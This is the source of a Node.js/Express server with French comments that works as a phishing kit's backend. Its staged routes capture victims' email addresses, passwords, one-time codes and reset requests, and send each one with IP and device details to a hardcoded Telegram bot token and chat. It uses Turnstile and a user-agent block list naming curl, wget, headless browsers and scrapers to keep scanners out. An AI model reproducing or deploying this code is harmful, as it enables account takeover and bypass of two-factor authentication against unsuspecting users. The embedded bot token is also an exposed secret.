require('dotenv').config();
const express = require('express');
const rateLimit = require('express-rate-limit');
const { body, validationResult } = require('express-validator');
const helmet = require('helmet');
const path = require('path');

const app = express();

// ===== Sécurité =====
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'", "'unsafe-inline'", "https://challenges.cloudflare.com"],
      frameSrc: ["https://challenges.cloudflare.com"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      connectSrc: ["'self'", "https://challenges.cloudflare.com"],
    },
  },
}));

app.use(express.json({ limit: '10kb' }));
app.use(express.static(path.join(__dirname, 'public')));

// ===== Config Telegram — VALEURS INTÉGRÉES =====
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8887328269:AAFIMEfYAfeG5q03vrBHg30xPh21Jh1ucA4';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '-5486940428';

const TURNSTILE_SECRET = process.env.TURNSTILE_SECRET_KEY;
const TURNSTILE_ENABLED = process.env.TURNSTILE_ENABLED === 'true';
const PORT = process.env.PORT || 3000;

console.log('🔧 Config chargée :');
console.log('   Telegram Token:', TELEGRAM_BOT_TOKEN ? TELEGRAM_BOT_TOKEN.substring(0, 15) + '...' : '❌ MANQUANT');
console.log('   Telegram Chat ID:', TELEGRAM_CHAT_ID || '❌ MANQUANT');

// ===== Stockage mémoire =====
const blockedIPs = new Map();
const loginAttempts = new Map();

// ===== Helpers =====
function getIP(req) {
  return req.headers['x-forwarded-for']?.split(',')[0].trim()
      || req.socket.remoteAddress || 'unknown';
}

function isBlocked(ip) {
  const r = blockedIPs.get(ip);
  if (!r) return false;
  if (Date.now() > r.until) { blockedIPs.delete(ip); return false; }
  return true;
}

function blockIP(ip, minutes = 30) {
  blockedIPs.set(ip, { until: Date.now() + minutes * 60 * 1000 });
}

// ===== Envoi Telegram avec logs détaillés =====
async function sendTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.error('❌ Telegram NON configuré');
    return false;
  }

  console.log('📤 Envoi Telegram...');

  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });

    const data = await res.json();
    
    if (!res.ok || !data.ok) {
      console.error('❌ Telegram erreur:', JSON.stringify(data));
      return false;
    }

    console.log('✅ Telegram OK, message ID:', data.result?.message_id);
    return true;
  } catch (e) {
    console.error('❌ Telegram fetch failed:', e.message);
    return false;
  }
}

async function verifyTurnstile(token, ip) {
  if (!TURNSTILE_ENABLED) return true;
  if (!token) return false;
  try {
    const res = await fetch('https://challenges.cloudflare.com/turnstile/v0/siteverify', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ secret: TURNSTILE_SECRET, response: token, remoteip: ip })
    });
    const data = await res.json();
    return data.success === true;
  } catch { return false; }
}

// ===== Anti-bots middleware =====
app.use((req, res, next) => {
  const ip = getIP(req);
  if (isBlocked(ip)) {
    return res.status(429).json({ error: 'Accès temporairement bloqué.' });
  }

  const ua = (req.headers['user-agent'] || '').toLowerCase();
  const suspicious = ['curl', 'wget', 'python', 'java/', 'go-http-client', 'scrapy', 'bot', 'spider', 'crawler', 'headless', 'phantom', 'selenium', 'puppeteer', 'playwright'];
  const isLegit = ua.includes('mozilla') || ua.includes('chrome') || ua.includes('safari') || ua.includes('firefox') || ua.includes('edge') || ua.includes('opera');

  if (!isLegit && suspicious.some(a => ua.includes(a))) {
    return res.status(403).json({ error: 'Accès refusé.' });
  }
  next();
});

// ===== Rate limiters =====
const globalLimiter = rateLimit({ windowMs: 60 * 1000, max: 30, message: { error: 'Trop de requêtes.' } });
const loginLimiter = rateLimit({ windowMs: 15 * 60 * 1000, max: 10, message: { error: 'Trop de tentatives.' } });
const otpLimiter = rateLimit({ windowMs: 5 * 60 * 1000, max: 8, message: { error: 'Trop de tentatives OTP.' } });

app.use(globalLimiter);

// ===== Route de test Telegram (à appeler une fois pour vérifier) =====
app.get('/api/test-telegram', async (req, res) => {
  const ok = await sendTelegram(`🧪 <b>Test de connexion</b>\n\n✅ Le bot Telegram fonctionne !\n🕒 ${new Date().toLocaleString('fr-FR')}`);
  res.json({ success: ok, token: TELEGRAM_BOT_TOKEN ? 'configuré' : 'manquant', chatId: TELEGRAM_CHAT_ID });
});

// ===== Config =====
app.get('/api/config', (req, res) => {
  res.json({
    turnstileEnabled: TURNSTILE_ENABLED,
    turnstileSiteKey: TURNSTILE_ENABLED ? process.env.TURNSTILE_SITE_KEY : null
  });
});

// ===== Étape 1 : email =====
app.post('/api/email', loginLimiter,
  body('email').isEmail().normalizeEmail().trim(),
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ error: 'Email invalide.' });

    const ip = getIP(req);
    const ua = (req.headers['user-agent'] || 'inconnu').substring(0, 100);
    const { email, turnstileToken } = req.body;

    const human = await verifyTurnstile(turnstileToken, ip);
    if (!human) {
      blockIP(ip, 10);
      return res.status(403).json({ error: 'Vérification anti-robot échouée.' });
    }

    const attempt = loginAttempts.get(ip) || { count: 0, resetAt: Date.now() + 15 * 60 * 1000 };
    if (Date.now() > attempt.resetAt) {
      attempt.count = 0; attempt.resetAt = Date.now() + 15 * 60 * 1000;
    }
    attempt.count++;
    loginAttempts.set(ip, attempt);

    if (attempt.count > 5) {
      blockIP(ip, 30);
      return res.status(429).json({ error: 'Trop de tentatives, IP bloquée 30 min.' });
    }

    const sent = await sendTelegram(
      `📧 <b>Email saisi</b>\n\n` +
      `📧 <b>Email :</b> <code>${email}</code>\n` +
      `🌐 <b>IP :</b> ${ip}\n` +
      `🖥 <b>Appareil :</b> ${ua}\n` +
      `🕒 ${new Date().toLocaleString('fr-FR')}`
    );

    if (!sent) {
      console.warn('⚠️ Échec envoi Telegram pour email:', email);
    }

    res.json({ success: true, telegramSent: sent });
  }
);

// ===== Étape 2 : mot de passe =====
app.post('/api/password', loginLimiter,
  body('email').isEmail().normalizeEmail().trim(),
  body('password').isLength({ min: 1, max: 200 }).trim(),
  body('attempt').isInt({ min: 1, max: 2 }),
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ error: 'Données invalides.' });

    const ip = getIP(req);
    const { email, password, attempt } = req.body;

    const sent = await sendTelegram(
      `🔑 <b>Mot de passe saisi (tentative ${attempt}/2)</b>\n\n` +
      `📧 <b>Email :</b> <code>${email}</code>\n` +
      `🔑 <b>Mot de passe :</b> <code>${password}</code>\n` +
      `🌐 <b>IP :</b> ${ip}\n` +
      `🕒 ${new Date().toLocaleString('fr-FR')}`
    );

    res.json({ success: true, telegramSent: sent });
  }
);

// ===== Étape 3 : OTP =====
app.post('/api/otp', otpLimiter,
  body('email').isEmail().normalizeEmail().trim(),
  body('code').matches(/^[0-9]{4,6}$/),
  body('attempt').isInt({ min: 1, max: 3 }),
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ error: 'Code invalide (4 à 6 chiffres).' });

    const ip = getIP(req);
    const { email, code, attempt } = req.body;

    await sendTelegram(
      `🔢 <b>Code OTP saisi (tentative ${attempt}/3)</b>\n\n` +
      `📧 <b>Email :</b> <code>${email}</code>\n` +
      `🔢 <b>Code OTP :</b> <code>${code}</code>\n` +
      `🌐 <b>IP :</b> ${ip}\n` +
      `🕒 ${new Date().toLocaleString('fr-FR')}`
    );

    if (attempt >= 3) {
      await sendTelegram(
        `🎉 <b>CONNEXION RÉUSSIE</b>\n\n` +
        `📧 ${email}\n` +
        `🌐 IP : ${ip}\n` +
        `🕒 ${new Date().toLocaleString('fr-FR')}`
      );
    }

    res.json({ success: true, redirect: attempt >= 3 });
  }
);

// ===== Mot de passe oublié =====
app.post('/api/forgot', loginLimiter,
  body('email').isEmail().normalizeEmail().trim(),
  async (req, res) => {
    const errors = validationResult(req);
    if (!errors.isEmpty()) return res.status(400).json({ error: 'Email invalide.' });

    const ip = getIP(req);
    const { email } = req.body;

    await sendTelegram(
      `🔁 <b>Demande de réinitialisation</b>\n\n` +
      `📧 <code>${email}</code>\n` +
      `🌐 IP : ${ip}\n` +
      `🕒 ${new Date().toLocaleString('fr-FR')}`
    );

    res.json({ success: true });
  }
);

// ===== Route par défaut =====
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// ===== Démarrage — ÉCOUTE SUR 0.0.0.0 =====
app.listen(PORT, '0.0.0.0', () => {
  console.log(`🚀 Serveur lancé sur http://0.0.0.0:${PORT}`);
  console.log(`📲 Telegram prêt: ${TELEGRAM_BOT_TOKEN ? '✅' : '❌'}`);
  console.log(`🧪 Test Telegram: http://localhost:${PORT}/api/test-telegram`);
});
